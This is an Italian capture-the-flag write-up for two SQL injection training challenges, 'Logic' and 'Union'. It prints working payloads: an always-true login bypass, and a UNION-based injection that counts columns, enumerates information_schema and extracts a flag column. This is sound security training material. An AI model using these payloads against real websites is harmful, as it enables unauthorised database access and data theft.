# SQL Injection

## Logic

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/logic. Realizzare una query per estrarre la flag dal database. 

La query viene eseguita inserendo l'input dell'utente dentro due apici ```'...'```:
```sql
SELECT * FROM login WHERE password = '*il tuo input*'
```

Si inserisce una condizione sempre verificata, sfruttando il fatto che l'input non è sanificato: ```' OR '1'='1```. Questo diventa:
```sql
SELECT * FROM login WHERE password = '' OR '1'='1'
```
Ottenendo la flag. 

## Union

Seguire le istruzioni al sito http://web-17.challs.olicyber.it/union. Realizzare una query per estrarre la flag dal database. 
La query eseguita è la seguente:
```sql
SELECT * FROM dummy_data WHERE id='*il tuo input*'
```

Per determinare il numero di colonne della query si utilizza come input ```1' OR 1=1 UNION SELECT 1,2,3,4,5,6 -- ```:
```sql
SELECT * FROM dummy_data WHERE id='1' OR 1=1 UNION SELECT 1,2,3,4,5,6 -- ' 
```
La tabella di partenza della query quindi contiene 6 colonne. Alternativamente si potrebbe utilizzare ```ORDER BY``` ed arrivare alla stessa soluzione, ```1' ORDER BY 6 -- ```:
```sql
SELECT * FROM dummy_data WHERE id='1' ORDER BY 6 -- '
```

Provando ad accedere allo ```schemata```, esce un errore dovuto al numero di colonne diverso, ```1' UNION SELECT schema_name FROM information_schema.schemata -- ```, per cui si inseriscono altre 5 colonne di di buffer, ```1' UNION SELECT schema_name,1,2,3,4,5 FROM information_schema.schemata -- ```. 
Inoltre per visualizzare solamente il risultato della query inserite si inserisce una condizione falsa prima dell'union ```1' AND 1=0 UNION SELECT schema_name,1,2,3,4,5 FROM information_schema.schemata -- ```, oppure semplicemente si omette il valore da assegnare ad ```id```:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT schema_name,1,2,3,4,5 FROM information_schema.schemata -- '
```
Poi si effettua lo stesso processo per determinare la tabella da considerare:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT table_name,1,2,3,4,5 FROM information_schema.tables -- '
```
Analizzando l'output, si sceglie di accedere alla tabella chiamata  ```real_data```, e visualizzare le sue colonne:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT column_name,2,3,4,5,6 FROM information_schema.columns WHERE table_name='real_data' -- '
```

A questo punto si può accedere direttamente alla colonna di interesse ```flag``` nella tabella ```real_data```:
```sql
SELECT * FROM dummy_data WHERE id='' UNION SELECT flag,2,3,4,5,6 FROM real_data -- '
```